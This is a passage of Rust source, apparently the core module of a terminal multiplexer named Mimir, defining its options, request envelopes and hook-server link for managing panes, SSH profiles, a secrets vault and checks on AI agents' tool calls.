//! The core: owns the panes and answers the requests of its clients.

use std::collections::{HashMap, HashSet};
use std::fmt;
use std::future::Future;
use std::path::PathBuf;
use std::sync::{Arc, Mutex, MutexGuard, TryLockError};

use mimir_proto::{
    pane_session_number, ErrorCode, Event, Exit, HostCapabilities, PaneAgent, PaneId, PaneRuntime,
    Request, Response,
};
use mimir_proto::{AgentEvent, AgentEventKind};

use mimir_term::{Terminal, TerminalOptions, MAX_COLUMNS, MAX_SCREEN_LINES};
use tokio::sync::{mpsc, oneshot};

use crate::agent;
use crate::askpass::{AskpassListener, AskpassServer, Ticket};
use crate::audit::change::{BegunAside, Intent, UsersChange};
use crate::audit::{AuditLog, AuditSink};
use crate::guard::{Call, Decision, Verdict};
use crate::harden::Hardened;
use crate::hardware_key::{Attempt, Authenticator, Guard, Held, KeyError, RESERVE};
use crate::hook_server::HookListener;
use crate::hooks::{self, HookState};
use crate::hooks_left::{HooksLeft, KnownThere};
use crate::host::{Host, HostError, LocalHost, PaneHooks, Session, SessionSpec};
use crate::host_keys;
use crate::host_sessions::{self, HostSessions};
use crate::input_latch::{InputLatch, InputSource, Stamp};
use crate::key_grant::KeyGrant;
use crate::key_login::{KeyLogin, KeyPlaces};
use crate::keyring::{Keyring, KeyringBackend};
use crate::lineage::ProcessId;
use crate::pane::{self, Backend, Closing, Command, PaneHandle, Staged, Stages};
use crate::pane_mark::PaneMark;
use crate::pane_numbers::PaneNumbers;
use crate::profiles::{Profiles, Unverified};
use crate::pty::{Kept, ProcessNumber, PtyEvent, PtySize};
use crate::record::too_many::TooMany;
use crate::record::{self, AgentRecord, RecordRate, RecordSite, RecordStore};
use crate::remote_hooks::{self, HookSender, HookServing, HostSettings, Planned};
use crate::retired_hosts::RetiredHosts;
use crate::screen_lock::ScreenLockBus;
use crate::screen_sources::{LockSource, ScreenLocks};
use crate::secrets::{
    read_export, Apart, Exported, KeyAnswer, KeyQuestion, Layout, Mine, NotApart, Proofs, Secret,
    SecretError, SecretId, SecretSource, Sources, Vault, VaultState, WayKind, RELYING_PARTY,
};
use crate::security_log::SecurityLog;
use crate::sessions_on_host;
use crate::settings_refused::SettingsRefused;
use crate::ssh::{quoted, upload_directory, SshClient, SshHost, MAX_UPLOAD};
use crate::ssh_keys::{HardwareKeygen, KeyError as SshKeyError, KeyStore, RuntimeDir};
use crate::talk_permit::TalkPermit;
use crate::tmux_offer;
use crate::vault_changes::{self, VaultChange};
use crate::vault_lock::LockTeller;
use mimir_proto::ssh::SshProfile;
use mimir_proto::{forward_problem, ForwardProblem};
use mimir_proto::{
    CheckState, HostChecking, HostFileAfter, HostHooks, HostHooksChange, HostHooksForward,
    PaneChecks, PermissionMode, RecordEntry, RecordLevel, RecordScope, RecordStatus,
};
use mimir_proto::{
    KeptSecret, KeyringEntry, KeyringStanding, KeyringStatus, SecretSlot, SecretText,
    SshKeygenOutcome, UploadSource, VaultStatus,
};
use mimir_proto::{KeyHeld, KeyRefusal, KeySends, KeyStatus, VaultProof, VaultWay, VaultWayKind};
use mimir_proto::{VaultHealth, VaultLayout, VaultLockReason, VaultLocking, VaultMemory};

/// Requests waiting for the core.
const REQUEST_QUEUE: usize = 256;
/// Events waiting for the client. While the queue is full the panes hold
/// their events back and stop reading from their programs.
const EVENT_QUEUE: usize = 256;
/// Longest text a single paste may have, in bytes.
const MAX_PASTE: usize = 8 << 20;
/// How long a host gets to say what the agents in all of its panes do,
/// unless the core is told otherwise.
const AGENT_PATIENCE: std::time::Duration = std::time::Duration::from_secs(5);
/// How many askers one round over the agents of all panes answers. Whoever
/// asks beyond that while the round is under way is told that the core is
/// busy.
const AGENT_ASKERS: usize = 64;
/// How long a host gets to say where in Git all of its panes work. One that
/// takes longer is left out with its panes: they show their titles.
const BRANCH_PATIENCE: std::time::Duration = std::time::Duration::from_secs(8);

/// Settings of a core. They are handed to the core once and not copied:
/// the hardware key in them is the one of this run.
pub struct CoreOptions {
    /// The program of a pane that is opened without a command.
    pub shell: PathBuf,
    /// Rows of history per pane.
    pub scrollback: usize,
    /// Where the environment of the programs differs from the one of this
    /// process: a variable with its value, or `None` to take it away.
    pub environment: Vec<(String, Option<String>)>,
    /// The tmux that keeps the sessions of panes opened with one.
    pub tmux: TmuxServer,
    /// What makes the boxes the panes on this machine run in (`docs/SPEC.md`,
    /// "Laufzeit eines Panes"). Whoever starts a core without it wants panes
    /// as in any other terminal: a test. The program always gives one, also
    /// where it does not find its own file; those then refuse every box.
    pub boxes: Option<Arc<crate::pane_box::Boxes>>,
    /// What they run in where nobody asks for one pane alone; a request
    /// changes it (`Request::SetPaneRuntime`). Without `boxes` a core begins
    /// with none, whatever stands here.
    pub pane_runtime: PaneRuntime,
    /// Where the core keeps its data as single entries (SSH profiles
    /// first). Without it everything that needs stored data is refused.
    pub data: Option<PathBuf>,
    /// The place of those entries where the program has opened it already,
    /// so that the window, the gate and the core hold the same one
    /// ([`crate::data_place`]). `None`: the core opens `data` itself, once.
    pub place: Option<crate::data_place::DataPlace>,
    /// Where the user's private SSH keys are looked for, to offer them for
    /// a profile. Without it none are offered.
    pub ssh_directory: Option<PathBuf>,
    /// The home of the user on this machine: a path of a profile that
    /// starts with `~/` is below it.
    pub home: Option<PathBuf>,
    /// The directory of the vault of secrets. Without one the core keeps
    /// no secret and says so.
    pub vault: Option<PathBuf>,
    /// The file in which the Go version of Mimir kept its SSH profiles,
    /// for the import the user can ask for. Never written.
    pub go_profiles: Option<PathBuf>,
    /// The directory of the entries of the user's own Mimir, for an
    /// instance with a name ([`crate::instance`]): from there the user may
    /// copy the SSH profiles (`Request::CopyProductionProfiles`). Only
    /// read. `None` in the user's own Mimir.
    pub production_data: Option<PathBuf>,
    /// The file in which the Go version of Mimir kept its known hosts, for
    /// the import the user can ask for. Never written. What is taken goes
    /// into the file of known hosts of `ssh` ([`SshClient::own_known_hosts`]).
    pub go_known_hosts: Option<PathBuf>,
    /// The `ssh` program for the hosts of the profiles, with the place for
    /// the sockets of its shared connections. Without it no pane is opened
    /// on a host.
    pub ssh: Option<SshClient>,
    /// The file in which the core notes where each profile led the last
    /// time ([`crate::last_ways`]), in the state of this device. Without it
    /// the question about a way no seal vouches for says that this is not
    /// known; it is asked all the same.
    pub last_ways: Option<PathBuf>,
    /// The marker of what was taken over once, without a vault, when
    /// entries that give a right began to need the user's word
    /// ([`crate::seal::TAKEN_OVER_FILE`], in the state of this device).
    /// Without it nothing is taken over: every such entry waits for the
    /// user.
    pub rights_taken_over: Option<PathBuf>,
    /// How long a host gets to say what the agents in all of its panes do
    /// when the core is asked about all panes at once. A host that takes
    /// longer is left out of that answer, with its panes.
    pub agent_patience: std::time::Duration,
    /// The hardware key this run can talk to, as a way into the vault.
    /// The core puts it behind the one guard of the run
    /// (`hardware_key::Guard`) and asks it nothing around that. Without
    /// one, whatever needs a hardware key is refused and says so.
    pub hardware_key: Option<Box<dyn Authenticator>>,
    /// The socket the hooks of agents in the panes on this machine send to
    /// ([`crate::hook_server`]), bound already. The core serves it for as
    /// long as it runs and puts its path into the environment of every
    /// pane on this machine. Without it no hook reaches the core, and what
    /// agents do is read from their session files alone.
    pub hooks: Option<HookListener>,
    /// The core's own log (`crate::security_log`): what it records about the
    /// vault, the seals, the record and the keyring, opened without any
    /// socket. The program names one. Options that name none have these lines
    /// go where the hook events go.
    pub security_log: SecurityLog,
    /// The directory of the record of what the agents did ("Aufzeichnung
    /// der Agenten", [`crate::record`]), beside the data and never in it.
    /// Without it nothing is recorded, and the window is told so.
    pub record: Option<PathBuf>,
    /// The socket of Mimir as the password helper of `ssh`
    /// ([`crate::askpass`]), bound already. With it and a vault, a profile
    /// whose password or passphrase is in the vault logs in with it. Without
    /// it `ssh` asks in the pane, as for every other profile.
    pub askpass: Option<AskpassListener>,
    /// The directory of the short-lived files of logins with an SSH key of
    /// Mimir's (`crate::ssh_keys::RuntimeDir`, below
    /// `$XDG_RUNTIME_DIR/mimir-rs/ssh-keys`). What a run that ended badly
    /// left there is removed at the start. Without it no login uses such a
    /// key and no key on a hardware key is made.
    pub ssh_keys: Option<PathBuf>,
    /// OpenSSH's `ssh-keygen`, which makes a key on a hardware key in a
    /// pane.
    pub ssh_keygen: PathBuf,
    /// The way to the system's keyring, the second source of secrets
    /// (`crate::keyring`). Without it a profile that names the keyring
    /// gets a clear refusal, and no other source stands in.
    pub keyring: Option<Box<dyn KeyringBackend>>,
    /// The bus on which logind says that the screen is locked or the
    /// machine goes to sleep, to lock the vault then
    /// ([`crate::screen_lock`]). The program gives the system bus; without
    /// one nothing is listened to, and the core says that it does not
    /// notice a screen lock.
    pub screen_lock_bus: Option<ScreenLockBus>,
    /// The bus on which the screen saver of the desktop says that it became
    /// active, the second source of a screen lock (`crate::screen_saver`).
    /// The program gives the session bus.
    pub screen_saver_bus: Option<ScreenLockBus>,
    /// What the protection of this process's memory did at its start
    /// ([`crate::harden::harden`]; `docs/SPEC.md`, "Tresor ohne Schutz des
    /// Speichers"). Where it did not hold as a whole, the vault does not
    /// open, is not set up and gets no new master password, unless the
    /// user chooses on the page "Vault" to open it in this run
    /// (`Request::OpenVaultUnprotected`), and the core serves no password
    /// helper at all, whatever is chosen. The program gives what `harden`
    /// returned. The default is [`Hardened::WHOLE`], for tests and
    /// embedders that harden nothing of their own: a test of the other case
    /// says "not hardened" here, and never depends on how the process that
    /// runs it stands.
    pub memory: Hardened,
    /// Why the vault stays shut in this run because of how the process was
    /// started (`docs/SPEC.md`, "Womit dieser Lauf gestartet wurde"): it
    /// was started with a variable that loads code into it (`LD_PRELOAD`,
    /// `LD_AUDIT`), or that could not be found out. The sentence is the
    /// core's refusal. Unlike an unprotected memory there is no "open
    /// anyway": the vault is not opened, not set up and gets no new master
    /// password until Mimir is started without it. `None`, the default,
    /// where nothing of the kind is known; the program says what it read.
    pub vault_shut_by_start: Option<String>,
    /// How often the watch over the vault looks, and after how many looks
    /// without a turn of the core's task it takes the core as hanging and
    /// locks the vault ([`crate::vault_watch`]).
    /// The default is the program's; a test of a core that hangs shortens
    /// it.
    pub core_watch: crate::vault_watch::Pace,
}

impl fmt::Debug for CoreOptions {
    /// The settings as they are, and of the hardware key only whether
    /// there is one: what a key would print of itself is not for the core
    /// to decide.
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        formatter
            .debug_struct("CoreOptions")
            .field("shell", &self.shell)
            .field("scrollback", &self.scrollback)
            .field("environment", &self.environment)
            .field("tmux", &self.tmux)
            .field("boxes", &self.boxes)
            .field("pane_runtime", &self.pane_runtime)
            .field("data", &self.data)
            .field("place", &self.place)
            .field("ssh_directory", &self.ssh_directory)
            .field("home", &self.home)
            .field("vault", &self.vault)
            .field("go_profiles", &self.go_profiles)
            .field("production_data", &self.production_data)
            .field("go_known_hosts", &self.go_known_hosts)
            .field("ssh", &self.ssh)
            .field("last_ways", &self.last_ways)
            .field("agent_patience", &self.agent_patience)
            .field("hardware_key", &self.hardware_key.is_some())
            .field("hooks", &self.hooks.as_ref().map(HookListener::path))
            .field("security_log", &self.security_log)
            .field("record", &self.record)
            .field("askpass", &self.askpass.as_ref().map(AskpassListener::path))
            .field("ssh_keys", &self.ssh_keys)
            .field("ssh_keygen", &self.ssh_keygen)
            .field("keyring", &self.keyring.is_some())
            .field("screen_lock_bus", &self.screen_lock_bus)
            .field("screen_saver_bus", &self.screen_saver_bus)
            .field("memory", &self.memory)
            .field("vault_shut_by_start", &self.vault_shut_by_start)
            .field("core_watch", &self.core_watch)
            .finish()
    }
}

/// Mimir's own tmux server: never the one the user works with.
#[derive(Debug, Clone)]
pub struct TmuxServer {
    /// The tmux to start.
    pub program: PathBuf,
    pub socket: TmuxSocket,
}

/// Which socket Mimir's tmux server listens on.
#[derive(Debug, Clone)]
pub enum TmuxSocket {
    /// A name in tmux's own directory (`tmux -L`).
    Name(String),
    /// A full path (`tmux -S`).
    Path(PathBuf),
}

impl TmuxSocket {
    /// Whether the system says that no file lies in any place where tmux
    /// would have put this socket. Any other answer is "it may": a file of
    /// whatever kind, also one nobody listens at any more, and a place that
    /// cannot be looked at. Looks at the disk, two files at most.
    pub(crate) fn is_nowhere(&self) -> bool {
        let user = rustix::process::getuid().as_raw();
        let places = match self {
            TmuxSocket::Path(path) => vec![path.clone()],
            TmuxSocket::Name(name) => crate::instance::tmux_socket_places(
                std::env::var_os("TMUX_TMPDIR").as_deref(),
                user,
                name,
            ),
        };
        places.iter().all(|place| {
            let found = std::fs::symlink_metadata(place);
            found.is_err_and(|error| error.kind() == std::io::ErrorKind::NotFound)
        })
    }
}

impl Default for TmuxServer {
    fn default() -> Self {
        Self {
            program: crate::helpers::path_of("tmux"),
            socket: TmuxSocket::Name(crate::instance::current().tmux_server()),
        }
    }
}

impl Default for CoreOptions {
    fn default() -> Self {
        Self {
            shell: PathBuf::from("/bin/sh"),
            // One number for the grid of the core and for every copy of it.
            scrollback: TerminalOptions::default().scrollback,
            environment: Vec::new(),
            tmux: TmuxServer::default(),
            boxes: None,
            pane_runtime: PaneRuntime::default(),
            data: None,
            place: None,
            ssh_directory: None,
            home: None,
            go_profiles: None,
            production_data: None,
            go_known_hosts: None,
            vault: None,
            ssh: None,
            last_ways: None,
            rights_taken_over: None,
            agent_patience: AGENT_PATIENCE,
            hardware_key: None,
            hooks: None,
            security_log: SecurityLog::default(),
            record: None,
            askpass: None,
            ssh_keys: None,
            ssh_keygen: crate::helpers::path_of("ssh-keygen"),
            keyring: None,
            screen_lock_bus: None,
            screen_saver_bus: None,
            memory: Hardened::WHOLE,
            vault_shut_by_start: None,
            core_watch: crate::vault_watch::Pace::default(),
        }
    }
}

impl CoreOptions {
    /// The settings for the user of this process: their login shell from
    /// `SHELL`, if that names a program by its full path.
    pub fn from_environment() -> Self {
        let shell = std::env::var_os("SHELL")
            .map(PathBuf::from)
            .filter(|shell| shell.is_absolute() && shell.is_file());
        // The sockets of shared SSH connections live where the system keeps
        // what belongs to this login and goes with it.
        let runtime = crate::instance::current().runtime(|name| std::env::var(name).ok());
        Self {
            shell: shell.unwrap_or_else(|| PathBuf::from("/bin/sh")),
            ssh_keys: crate::ssh_keys::runtime_path(|name| std::env::var(name).ok()),
            ssh: runtime
                .map(|runtime| SshClient::for_user(runtime.join(crate::ssh::CONTROL_DIRECTORY))),
            ..Self::default()
        }
    }
}

/// What a pane on a host is opened for (`open_ssh_pane`).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Way {
    /// A pane the user opened in the window.
    Pane,
    /// The same, for a session whose pane the user had isolated: a shell
    /// that is made anew for it keeps its history in no file.
    IsolatedPane,
    /// Only the first step of the login (`Request::TestSshProfile`).
    Test,
    /// A pane an AI client of the control interface asked for: only with
    /// the profile as it reaches clients, read and checked at once.
    ForClient,
}

/// Mimir's own file of known hosts at one look: whether it is as sealed,
/// and its digest if it is there (`crate::host_keys::own_file`).
type KnownHostsSeen = (mimir_proto::ssh::KnownHostsCheck, Option<String>);

/// What was looked up beside a profile as it was read for a pane, for the
/// question about its way.
struct WaySeen {
    known_hosts: KnownHostsSeen,
    /// Where the profile led the last time, by Mimir's note
    /// (`crate::last_ways`); looked up only where the seal does not count.
    last: Option<crate::last_ways::Way>,
    /// The digest of the login and of what the user's SSH settings make of
    /// the way ([`settings_of_way`]); asked only where the seal does not
    /// count.
    settings: Option<String>,
    /// The local file with the user's shell settings, if the shell of the
    /// profile starts with one, and why it has to be asked about before it
    /// is sent, if it has.
    own_shell: Option<(
        crate::own_shell::Seen,
        Option<mimir_proto::ProfileRestriction>,
    )>,
}

/// What `ssh` makes of the way of a profile, as a digest
/// (`SshHost::way_settings`). It connects to nothing. `None` where that
/// could not be asked.
async fn settings_of_way(
    client: Option<SshClient>,
    profile: &mimir_proto::ssh::SshProfile,
) -> Option<String> {
    let host = SshHost::new(profile.clone(), client?).ok()?;
    host.way_settings().await
}

/// A way to a host as the user is asked about it, where the seal of its
/// profile does not count: what a yes is a yes to, and nothing else.
#[derive(Debug, Clone, PartialEq)]
struct WayAsked {
    /// The sealed part of the profile, as its entry said it
    /// (`crate::profiles::Vouch::content`).
    profile: serde_json::Value,
    /// Mimir's own file of known hosts, which `ssh` reads on that way.
    known_hosts: KnownHostsSeen,
    /// What the user's SSH settings make of the way.
    settings: Option<String>,
    /// The file with the user's shell settings as it was looked at.
    own_shell: Option<crate::own_shell::Seen>,
}

/// The question a pane asks about its way, kept until its answer.
struct WayQuestion {
    /// The id of the profile.
    profile: String,
    asked: WayAsked,
    /// The way as it was shown, for the entry a yes leaves in the log.
    shown: crate::audit::WayDetails,
    /// The profile counts, and the question is about the file with the
    /// user's shell settings.
    asks_about_shell: bool,
    /// The session the pane was to take up.
    session: Option<String>,
}

/// What the user said, or has yet to say, before the login of a pane.
#[derive(Default)]
struct LoginWord {
    /// The answer to the question about other keys, for this one login.
    once: Option<mimir_proto::ssh::OtherKeysAnswer>,
    /// The question about the way, if it has to be asked: nothing starts
    /// then.
    unconfirmed: Option<mimir_proto::ssh::ConnectFailure>,
    /// The file with the user's shell settings as it was looked at.
    own_shell: Option<crate::own_shell::Seen>,
}

enum Envelope {
    /// With whose it is and when it came, for what of it is input
    /// (`crate::input_latch`).
    Request(Request, Stamp, oneshot::Sender<Response>),
    /// Text and Enter for the agent of a pane, with what lets them go in
    /// ([`talk_to`]).
    Talk(talk_to::Wanted, oneshot::Sender<Response>),
    /// One write of such a call: looked at once more here, where it is
    /// written ([`talk_to`]).
    TalkWrite(talk_to::Write, oneshot::Sender<Response>),
    /// A profile was read from the disk for a pane on its host; the core
    /// goes on with it where it left the request.
    OpenOnHost {
        /// The profile as the use takes it: restricted where its seal does
        /// not count (`crate::profiles::ProfileUse`).
        profile: Box<crate::profiles::ProfileUse>,
        /// A session of the profile that the pane takes up, and whether the
        /// core remembers it: one it remembers is made anew if the host
        /// has lost it, any other has to be there.
        session: Option<(String, bool)>,
        size: PtySize,
        /// Only the login is tested: the pane runs the first step alone
        /// (`Request::TestSshProfile`).
        test: bool,
        /// The pane is isolated ([`Way::IsolatedPane`]).
        isolated: bool,
        /// The entry of the session says that its pane was isolated
        /// (`Event::PaneWasIsolated`).
        was_isolated: bool,
        /// No entry says that it was: nothing proves otherwise
        /// (`IsolatedHow::Unproven`).
        is_unproven: bool,
        /// The session is, or cannot be told from, one a pane ran isolated
        /// in under another name (`closed::entered_on_host`): the pane
        /// begins closed as that one.
        as_marked: bool,
        /// The user's answer to the question about other keys, for this
        /// one login (`Request::AnswerOtherKeys`).
        once: Option<mimir_proto::ssh::OtherKeysAnswer>,
        /// Mimir's own file of known hosts as it stood when the profile was
        /// read, and where the profile led the last time.
        seen: Box<WaySeen>,
        reply: oneshot::Sender<Response>,
    },
    /// The user's yes to the way a pane asked about is in the log: now it
    /// holds, and the pane is opened (`Request::ConnectUnconfirmed`).
    WayConfirmed {
        question: Box<WayQuestion>,
        test: bool,
        columns: u16,
        rows: u16,
        reply: oneshot::Sender<Response>,
    },
    /// The host has said whether a session of this machine that is to be
    /// opened anew is gone and whether its directory is there; the core
    /// goes on with it where it left the request.
    Reopen {
        session: String,
        /// The directory to start in; `None` for home.
        directory: Option<String>,
        /// Whether the session was gone.
        anew: bool,
        /// Whether the directory that was asked for is not there.
        at_home: bool,
        /// What tmux shows of the session, where it was asked
        /// (`closed::seen`).
        shown: closed::Seen,
        columns: u16,
        rows: u16,
        isolated: bool,
        reply: oneshot::Sender<Response>,
    },
    /// tmux was asked about a session of this machine that a pane is to
    /// be opened in (`closed`).
    OpenMarked(Box<closed::MarkedOpen>),
    /// A round over the agents of all panes is done, and this is what it
    /// found; `None` if it did not come to an end. The core answers who
    /// waits for it and keeps what is to be remembered.
    AgentsFound(Option<agent::Round>),
    /// The hook server asks which panes a line with this mark may be for.
    HookCandidates {
        mark: PaneMark,
        reply: oneshot::Sender<hooks::Candidates>,
    },
    /// Whoever takes a connection asks whether this process is the first one
    /// of a pane with a box ([`boxed_panes`]).
    IsBox {
        process: u32,
        reply: oneshot::Sender<bool>,
    },
    /// A line of a hook was proven to come from this pane and is in the
    /// audit log: the core takes what it says.
    HookEvent {
        pane: PaneId,
        mark: PaneMark,
        event: AgentEvent,
        at_ms: u64,
        /// The Claude Code process nearest above the sender, if one was
        /// found ([`hooks::bound::nearest`]): whose hook it was.
        sender: Option<ProcessId>,
    },
    /// The socket of the hooks of a connection to the host of this profile
    /// asks which pane of that host has this mark.
    RemotePane {
        profile: String,
        mark: PaneMark,
        reply: oneshot::Sender<Option<PaneId>>,
    },
    /// A line of a hook on the host of this profile is for this pane and is
    /// in the audit log: the core takes what it says.
    RemoteHookEvent {
        profile: String,
        pane: PaneId,
        mark: PaneMark,
        event: AgentEvent,
        at_ms: u64,
    },
    /// A pane has taken input that answers a question of Claude Code
    /// (only that it did; nothing of the input).
    AnswerDelivered {
        pane: PaneId,
        keys: mimir_agents::AnswerKeys,
        /// It is the user's own, or has their yes.
        is_the_users: bool,
        /// It is an Enter of theirs that may have sent off a prompt, by this
        /// number.
        enter: Option<u64>,
    },
    /// Which agent of this machine was in front of the pane when it took the
    /// Enter of that number: the one that got it
    /// ([`question_doubt`]). `None` where nobody can say.
    FrontAtEnter {
        pane: PaneId,
        enter: u64,
        agent: Option<ProcessId>,
    },
    /// A checking hook of this machine may have had the agent of this pane ask
    /// so long ago, and could tell nobody (`hooks_here::silence_of`). Whether
    /// that holds an Enter now.
    CheckerWasSilent {
        pane: PaneId,
        ago: std::time::Duration,
        reply: oneshot::Sender<bool>,
    },
    /// No hook of this machine will tell of the Enter of the user's that the
    /// pane took at this moment (`hooks_here`). `heard`: whose hooks were
    /// heard of the pane when that was looked up.
    NoHookTells {
        pane: PaneId,
        at: std::time::Instant,
        heard: hooks_here::Heard,
    },
    /// Lines of hooks on the host of this profile were lost to a limit:
    /// one of this pane, or lines nobody read (`None`).
    RemoteHookLost {
        profile: String,
        pane: Option<PaneId>,
        /// How many since the core was told last.
        lines: u32,
    },
    /// A pane on a host entered a session that was there already, with
    /// this mark in its environment: the hooks in it name that mark.
    SessionMark {
        pane: PaneId,
        mark: PaneMark,
    },
    /// The checking hook of an agent in this pane asked about a call, and
    /// this is what was decided: counted for the window, nothing of the
    /// call kept.
    Checked {
        site: RecordSite,
        pane: PaneId,
        verdict: Verdict,
        mode: Option<PermissionMode>,
        about: About,
        at_ms: u64,
    },
    /// The checking hook of an agent in this pane said that its last word on
    /// a call is a question, with the rule: Claude Code asks its user
    /// because of Mimir, whoever made the hook ask
    /// (`hook_server::answer_check`).
    HookAsked {
        pane: PaneId,
        rule: &'static str,
        /// Which call, where the hook said so, and whose hook it was.
        about: About,
        /// Whether the core did not know of the question yet.
        reply: oneshot::Sender<bool>,
    },
    /// The checking hook of an agent in this pane said that its last word on
    /// this call is no question (`hook_server::answer_check`).
    HookSettled {
        pane: PaneId,
        call: String,
        by: Speaker,
        reply: oneshot::Sender<()>,
    },
    /// The checking hook of an agent in this pane has the question about this
    /// call put in the window and waits: it asks nothing in the terminal
    /// (`hook_server::hold`).
    HookHolds {
        pane: PaneId,
        call: String,
    },
    /// A line of a hook of this machine was lost a moment ago: one of this
    /// pane, or one nobody can say whose it was (`None`): any pane here may
    /// miss it.
    LocalHooksLost(Option<PaneId>),
    /// The checking hook of an agent in a pane holds a call
    /// (`hook_server::hold`): the core keeps the question, tells the window,
    /// and gives back where the hook server hears how it ended; or the word
    /// for the hook where it holds nothing.
    HoldCall {
        put: Box<held_calls::Put>,
        reply: oneshot::Sender<Result<held_calls::Waiting, &'static str>>,
    },
    /// A held call is over without an answer of anybody: its time ran out,
    /// its hook is gone, or a vault was locked.
    HeldOver {
        question: u64,
        why: held_calls::Unanswered,
    },
    /// A question that also stands in the terminal of a pane was answered in
    /// Mimir, and the entry of that answer is in the log: the core may press
    /// the key for it ([`terminal_key`]).
    TerminalAnswer {
        pane: PaneId,
        call: String,
        yes: bool,
    },
    /// This agent is in front of a pane whose dialog waits for a key of the
    /// core's ([`terminal_key`]).
    FrontForKey {
        pane: PaneId,
        call: String,
        agent: mimir_proto::AgentInFront,
    },
    /// A word of a hook on a call that stands in a terminal was not taken:
    /// the core presses no key for that call ([`terminal_key`]).
    TerminalDoubt {
        pane: PaneId,
        call: String,
    },
    /// Has the core take a pane for one on this host that has this mark, for
    /// a test.
    #[cfg(test)]
    OnHost(PaneId, Arc<SshHost>, PaneMark),
    /// Has the core take a pane for one that came back to its session, for a
    /// test.
    #[cfg(test)]
    CameBack(PaneId),
    /// Has the core forget what it heard of a pane, as a new run has not
    /// heard it, for a test.
    #[cfg(test)]
    ForgetHeard(PaneId),
    /// Whether an Enter in this pane is the user's alone, and whether a
    /// question of the hook is in the books, for a test: who is in front of a
    /// pane on a host nobody can make up.
    #[cfg(test)]
    IsTheUsers(PaneId, oneshot::Sender<(bool, bool)>),
    /// Whether everything is through that the core looks at behind an answer
    /// a pane took (`agent_state`).
    #[cfg(test)]
    AllIsLookedAt(oneshot::Sender<bool>),
    /// A line of the record of the agents was proven for this pane and is
    /// in the log of hooks: the core keeps what its level lets it keep.
    Record {
        site: RecordSite,
        pane: PaneId,
        record: Box<AgentRecord>,
        at_ms: u64,
    },
    /// The checking hook judged a call for this pane: a denial or a
    /// question goes into the record of the pane if it is on.
    RecordCheck {
        site: RecordSite,
        pane: PaneId,
        call: Box<Call>,
        verdict: Verdict,
        at_ms: u64,
    },
    /// A plan for the hooks of a host was made: the core keeps it under its
    /// token until the user says yes or another plan replaces it.
    PlanMade {
        planned: Box<Planned>,
        reply: oneshot::Sender<Response>,
    },
    /// A program of a pane on this machine was started away from the
    /// core, or was not: the core adopts it and answers the request
    /// ([`start`]).
    Started {
        opened: Box<Result<Session, HostError>>,
        arrived: Option<entered::Arrived>,
        after: start::After,
        reply: oneshot::Sender<Response>,
    },
    Stop(oneshot::Sender<()>),
    /// Has the task of the core panic, for a test of what follows.
    #[cfg(test)]
    Panic,
    /// Has the task of the core stand still until the other end is
    /// dropped, for a test of what follows.
    #[cfg(test)]
    Hang(std::sync::mpsc::Receiver<()>),
}

/// The way of the hook server into the core. It does not keep the core
/// alive: a core that has stopped answers nothing.
#[derive(Clone)]
pub(crate) struct CoreLink(mpsc::WeakSender<Envelope>);

impl CoreLink {
    /// The panes a line with this mark may be for, as the core sees them
    /// now. `None` if the core has stopped.
    pub(crate) async fn candidates(&self, mark: PaneMark) -> Option<hooks::Candidates> {
        let (reply, answer) = oneshot::channel();
        {
            let core = self.0.upgrade()?;
            core.send(Envelope::HookCandidates { mark, reply })
                .await
                .ok()?;
        }
        answer.await.ok()
    }

    /// Hands the core an event that was proven for a pane. It is in the
    /// core's queue when this returns, before anything that is asked later.
    pub(crate) async fn deliver(
        &self,
        pane: PaneId,
        mark: PaneMark,
        event: AgentEvent,
        at_ms: u64,
        sender: Option<ProcessId>,
    ) {
        if let Some(core) = self.0.upgrade() {
            let _ = core
                .send(Envelope::HookEvent {
                    pane,
                    mark,
                    event,
                    at_ms,
                    sender,
                })
                .await;
        }
    }

    /// Tells the core that lines of hooks on the host of this profile
    /// were lost to a limit: one of this pane, or lines nobody read.
    pub(crate) async fn lost_remote(&self, profile: &str, pane: Option<PaneId>, lines: u32) {
        if let Some(core) = self.0.upgrade() {
            let _ = core
                .send(Envelope::RemoteHookLost {
                    profile: profile.to_owned(),
                    pane,
                    lines,
                })
                .await;
        }
    }

    /// The pane of the host of this profile with exactly this mark, if
    /// there is exactly one. `None` if the core has stopped.
    pub(crate) async fn remote_pane(&self, profile: &str, mark: PaneMark) -> Option<PaneId> {
        let (reply, answer) = oneshot::channel();
        {
            let core = self.0.upgrade()?;
            let asked = Envelope::RemotePane {
                profile: profile.to_owned(),
                mark,
                reply,
            };
            core.send(asked).await.ok()?;
        }
        answer.await.ok().flatten()
    }

    /// Tells the core what the checking hook decided for the agent of a
    /// pane.
    pub(crate) async fn checked(
        &self,
        site: RecordSite,
        pane: PaneId,
        verdict: Verdict,
        (mode, about): (Option<PermissionMode>, About),
        at_ms: u64,
    ) {
        if let Some(core) = self.0.upgrade() {
            let _ = core
                .send(Envelope::Checked {
                    site,
                    pane,
                    verdict,
                    mode,
                    about,
                    at_ms,
                })
                .await;
        }
    }

    /// Tells the core that the checking hook of the agent of a pane has
    /// Claude Code ask its user, and by which rule. Back once the core has
    /// taken it in: whether it was news to it (`true` as well if the core has
    /// stopped).
    pub(crate) async fn hook_asked(&self, pane: PaneId, rule: &'static str, about: About) -> bool {
        let (reply, answer) = oneshot::channel();
        {
            let Some(core) = self.0.upgrade() else {
                return true;
            };
            let told = Envelope::HookAsked {
                pane,
                rule,
                about,
                reply,
            };
            if core.send(told).await.is_err() {
                return true;
            }
        }
        answer.await.unwrap_or(true)
    }

    /// Tells the core that the checking hook of the agent of a pane asks
    /// nothing about this call. Back once the core has taken it in.
    pub(crate) async fn hook_settled(&self, pane: PaneId, call: String, by: Speaker) {
        let (reply, answer) = oneshot::channel();
        {
            let Some(core) = self.0.upgrade() else {
                return;
            };
            let told = Envelope::HookSettled {
                pane,
                call,
                by,
                reply,
            };
            if core.send(told).await.is_err() {
                return;
            }
        }
        let _ = answer.await;
    }

    /// Tells the core that the checking hook of the agent of a pane has this
    /// call held, and asks nothing in the terminal.
    pub(crate) async fn hook_holds(&self, pane: PaneId, call: String) {
        if let Some(core) = self.0.upgrade() {
            let _ = core.send(Envelope::HookHolds { pane, call }).await;
        }
    }

    /// Tells the core that a line of a hook of this machine was lost: one of
    /// this pane, or of any.
    pub(crate) async fn lost_local(&self, pane: Option<PaneId>) {
        if let Some(core) = self.0.upgrade() {
            let _ = core.send(Envelope::LocalHooksLost(pane)).await;
        }
    }

    /// Hands the core a line of the record of the agents, proven for a
    /// pane.
    pub(crate) async fn record(
        &self,
        site: RecordSite,
